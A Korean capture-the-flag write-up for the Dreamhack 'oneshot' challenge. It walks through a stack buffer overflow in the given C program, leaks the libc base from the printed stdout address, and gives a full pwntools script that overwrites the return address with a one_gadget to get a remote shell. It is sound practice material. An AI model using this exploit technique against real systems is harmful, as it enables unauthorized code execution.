### 🍞 개념

---

### 🔎 코드 분석

---

```c
// gcc -o oneshot1 oneshot1.c -fno-stack-protector -fPIC -pie

#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGALRM, alarm_handler);
    alarm(60);
}

int main(int argc, char *argv[]) {
    char msg[16];
    size_t check = 0;

    initialize();

    printf("stdout: %p\n", stdout);

    printf("MSG: ");
    read(0, msg, 46);

    if(check > 0) {
        exit(0);
    }

    printf("MSG: %s\n", msg);
    memset(msg, 0, sizeof(msg));
    return 0;
}

```

<img width="378" height="302" alt="image" src="https://github.com/user-attachments/assets/54bbbf78-876c-40b8-84a6-4864cd8dfeb5" />

NX랑 PIE가 적용되어 있기 때문에 제약이 많아보임

Canary가 없기 때문에 버퍼 오버플로우 전략 정도 생각 가능하다

<img width="1364" height="1190" alt="image" src="https://github.com/user-attachments/assets/dcd43dec-0b7f-46d0-ab95-b76acf4365b0" />

`rbp-0x20`에 `msg`, `rbp-0x8`에 `check`가 존재함

```c
if(check > 0) {
        exit(0);
    }
```

check가 0보다 크면 바로 exit 

```c
    printf("MSG: ");
    read(0, msg, 46);
```

`read`로 46만큼을 받는데 0x20은 32이므로 충분한 공간은 아닌 것으로 확인됨

```c
    printf("stdout: %p\n", stdout);
```

`stdout`의 주소를 출력해주기 때문에 libc base를 구하기 쉬워보인다

### 🗡️ 익스플로잇

---

해당 문제는 이름에서도 알 수 있듯이 `one_gadget`을 사용하는 문제이다

버퍼 오버플로우가 가능하지만, ROP를 이용해서 버퍼 오버플로우 하기에 공간이 충분치 않다. read 함수를 통해서는 RET의 일부만 덮을 수 있다

46바이트를 받지만 msg(버퍼)가 `rbp-0x20`에 있기 때문에 SFP 8바이트 전체와 RET의 하위 6바이트만 덮을 수 있다 (카나리 없음)

바로 one gadget으로 점프하자

<img width="1138" height="584" alt="image" src="https://github.com/user-attachments/assets/c2ad20cc-f5f4-4cbe-9281-83c9c1231737" />

`one_gadget` 명령어를 libc에 돌려보면 이렇게 4개가 나온다

각각 제약조건이 달라 어떤 가젯이 될지 모르는데, 4개밖에 없기 때문에 그냥 하나하나 다 실행해봐도 됨

ASLR이 적용되어 있기 때문에 바로 사용할 수 있는게 아니고 libc base를 더해줘야 한다 → libc base의 leak이 필요하다

```c
    printf("stdout: %p\n", stdout);
```

시작할 때 `stdout`의 주소를 출력해주기 때문에 ROP 가젯 등으로 함수를 실행시켜 알아낼 필요가 없다

```c
stdout_offset = libc.symbols["_IO_2_1_stdout_"]

p.recvunil(b'stdout: ')
stdout = int(p.recvline(), 16)

libc_base = stdout - stdout_offset
```

`check`가 0보다 크면 `exit`되면서 프로그램이 의도치않게 종료될 가능성이 있으므로 0으로 채워준다

```python
gadgets = [0x45216, 0x4526a, 0xf02a4, 0xf1147]

one_gadget = gadgets[0] + libc_base

payload = b'\x00' * 0x20
payload += b'A'*8
payload += p64(one_gadget)[:8]
```

```python
from pwn import *

p = remote("host3.dreamhack.games", 16651)
libc = ELF('./libc.so.6')

stdout_offset = libc.symbols["_IO_2_1_stdout_"]

p.recvuntil(b'stdout: ')
stdout = int(p.recvline(), 16)

libc_base = stdout - stdout_offset

gadgets = [0x45216, 0x4526a, 0xf02a4, 0xf1147]

one_gadget = gadgets[0] + libc_base

payload = b'\x00' * 0x20
payload += b'A'*8
payload += p64(one_gadget)[:8]

p.sendafter(b'MSG: ', payload)
p.recvline()

p.interactive()
```
